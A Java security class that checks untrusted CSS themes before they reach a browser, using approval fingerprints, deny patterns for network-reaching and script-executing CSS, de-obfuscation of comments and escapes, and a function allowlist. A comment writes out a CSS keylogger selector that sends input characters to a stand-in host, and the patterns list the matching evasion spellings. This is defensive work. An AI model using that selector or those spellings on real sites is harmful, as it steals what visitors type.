package com.osuserverlist.koneko.theme;

import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * The checks a theme has to pass before it reaches a browser.
 *
 * <p>A theme comes from somewhere else, so everything here treats it as hostile input rather
 * than as configuration. Two separate questions are asked: is this payload still the one
 * somebody approved, and is this CSS safe to put on a real page.
 *
 * <p>The one thing deliberately not here is the custom JavaScript. It is not sanitised,
 * because sanitising a language is not a thing that works; it is confined instead, in a
 * sandboxed frame with an opaque origin, which is the frontend's job.
 */
public final class ThemeSecurity {

    /**
     * CSS at-rules that pull in a second stylesheet or reach the network. A theme's CSS lands
     * on the real page, so an {@code @import} is an unreviewed payload arriving after the
     * approved one, and it would carry the visitor's IP to whoever serves it.
     */
    private static final Pattern FORBIDDEN_AT_RULES =
            Pattern.compile("@(?:import|namespace|document)\\b", Pattern.CASE_INSENSITIVE);

    /**
     * Remote {@code url()} targets. Local ones - data: and blob: - stay allowed, because a
     * theme that cannot carry its own background image is not much of a theme.
     *
     * <p>The reason this matters beyond privacy: a selector like
     * {@code input[value^="a"] { background: url(//host/a) }} turns a stylesheet into a
     * keylogger, one request per character.
     */
    private static final Pattern REMOTE_URL = Pattern.compile(
            "(?:url\\s*\\(|(?:src|image|image-set)\\s*\\((?:[^)]*,)?)\\s*['\"]?\\s*(?:[a-z]+:)?[/\\\\]{2}", Pattern.CASE_INSENSITIVE);

    /** Legacy IE construct that executes script from a stylesheet. Cheap to refuse. */
    private static final Pattern CSS_EXPRESSION =
            Pattern.compile("expression\\s*\\(|behaviou?r\\s*:|-moz-binding", Pattern.CASE_INSENSITIVE);

    /**
     * The characters a CSS custom property may contain: colours, lengths, keywords and simple
     * lists - the vocabulary of a colour scheme. Notably absent are the colon and the
     * semicolon, so a value cannot close its own declaration and start another one.
     *
     * <p>Parentheses are allowed, because {@code rgb()} and {@code calc()} are the point of a
     * colour scheme, which is why this pattern alone is not enough - see the two below.
     */
    private static final Pattern SAFE_VARIABLE_VALUE =
            Pattern.compile("^[#\\w\\s.,%()/-]{1,120}$");

    /** Finds every function call in a value, so each one can be checked by name. */
    private static final Pattern VARIABLE_FUNCTION_CALL = Pattern.compile("([a-zA-Z-]+)\\s*\\(");

    /**
     * The functions a value may call. An allowlist rather than a denylist because the
     * dangerous ones are the ones that reach the network - {@code url()}, {@code image-set()},
     * {@code attr()} - and new ones keep being added to CSS.
     */
    private static final Pattern VARIABLE_FUNCTION_ALLOWLIST = Pattern.compile(
            "^(?:rgb|rgba|hsl|hsla|calc|var|min|max|clamp|linear-gradient|radial-gradient)$",
            Pattern.CASE_INSENSITIVE);

    private ThemeSecurity() {
    }

    /**
     * The fingerprint an approval is attached to.
     *
     * <p>Consent is given for a payload, not for a name. A new version of a theme would
     * otherwise inherit an approval given once, months ago, for something else entirely.
     */
    public static String fingerprint(String canonicalJson) {
        try {
            MessageDigest digest = MessageDigest.getInstance("SHA-256");
            byte[] hash = digest.digest(canonicalJson.getBytes(StandardCharsets.UTF_8));
            StringBuilder hex = new StringBuilder(hash.length * 2);

            for (byte b : hash) {
                hex.append(Character.forDigit((b >> 4) & 0xF, 16));
                hex.append(Character.forDigit(b & 0xF, 16));
            }

            return hex.toString();
        } catch (NoSuchAlgorithmException e) {
            // SHA-256 is required of every JVM; if it is missing the platform is not one
            // this code can make any promises on.
            throw new IllegalStateException("SHA-256 is unavailable", e);
        }
    }

    /**
     * Whether a stylesheet may be applied to a real page.
     *
     * <p>CSS cannot be confined the way the JavaScript is: styling the actual page is the whole
     * point of it, so there is no frame to put it in. What is left is refusing the constructs
     * that turn a stylesheet into something other than styling - a second payload, a network
     * side channel, or script execution.
     *
     * @return the CSS unchanged when it passes
     * @throws IllegalArgumentException naming the construct that failed
     */
    public static String requireSafeCss(String css) {
        if (css == null || css.isBlank()) {
            return "";
        }

        if (css.length() > 200_000) {
            throw new IllegalArgumentException("Theme CSS is larger than 200 KB.");
        }

        // Once as it is, and once without comments and escapes: u\\72l( and @im/**/port are spellings of the same thing. Both,
        // because a comment inside of a text is none.
        for (String spelling : new String[] { css, plain(css) }) {
            if (FORBIDDEN_AT_RULES.matcher(spelling).find()) {
                throw new IllegalArgumentException(
                        "Theme CSS may not use @import, @namespace or @document.");
            }

            if (REMOTE_URL.matcher(spelling).find()) {
                throw new IllegalArgumentException(
                        "Theme CSS may not reference remote URLs. Inline images as data: URIs.");
            }

            if (CSS_EXPRESSION.matcher(spelling).find()) {
                throw new IllegalArgumentException(
                        "Theme CSS may not use expression(), behavior or -moz-binding.");
            }
        }

        return css;
    }

    private static final Pattern COMMENT = Pattern.compile("/\\*.*?(?:\\*/|$)", Pattern.DOTALL);
    private static final Pattern ESCAPE = Pattern.compile("\\\\(?:([0-9a-fA-F]{1,6})\\s?|(.))", Pattern.DOTALL);

    /** The stylesheet without comments, and with every escaped character written out. */
    private static String plain(String css) {
        return ESCAPE.matcher(COMMENT.matcher(css).replaceAll("")).replaceAll(match -> {
            String character = match.group(2);
            if (character == null) {
                int code = Integer.parseInt(match.group(1), 16);
                character = Character.isValidCodePoint(code) ? Character.toString(code) : "";
            }
            return Matcher.quoteReplacement(character);
        });
    }

    /** Whether a custom property name is one a theme may set. */
    public static boolean isSafeVariableName(String name) {
        return name != null && name.startsWith("--") && name.length() <= 64
                && name.matches("^--[a-zA-Z0-9-]+$");
    }

    /**
     * Whether a custom property value is within the vocabulary of a colour scheme.
     *
     * <p>Functions are allowed by name rather than by shape, so {@code rgb(...)} passes and
     * {@code url(...)} does not, however it is spelled.
     */
    public static boolean isSafeVariableValue(String value) {
        if (value == null || value.isBlank() || !SAFE_VARIABLE_VALUE.matcher(value).matches()) {
            return false;
        }

        // Any function call in the value has to be one of the known-harmless ones.
        Matcher functions = VARIABLE_FUNCTION_CALL.matcher(value);

        while (functions.find()) {
            if (!VARIABLE_FUNCTION_ALLOWLIST.matcher(functions.group(1)).matches()) {
                return false;
            }
        }

        return true;
    }
}
